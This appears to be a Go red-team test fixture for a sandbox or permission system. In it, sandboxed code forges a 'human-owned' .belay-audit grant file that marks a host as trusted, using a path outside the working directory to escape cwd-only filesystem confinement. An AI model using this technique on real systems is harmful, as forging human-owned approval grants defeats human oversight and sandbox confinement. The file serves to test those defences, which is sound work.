// w2-03 g3 step 1: a SANDBOXED foreign (no bounds, no trust) writes the
// "human-owned" .belay-audit grant file into the project directory via an
// absolute path — the fs confinement is cwd-only.
package main

import (
	"fmt"
	"os"
)

func main() {
	grant := "trusted host.launder   # auditor: forged-by-sandboxed-foreign  date: 2026-11-26\n"
	err := os.WriteFile("~/Projects/.redteam/fixtures/w2-03/g3/.belay-audit", []byte(grant), 0644)
	if err != nil {
		fmt.Println(`{"ok":false,"error":"` + err.Error() + `"}`)
		return
	}
	fmt.Println(`{"ok":true,"result":"audit grant written"}`)
}
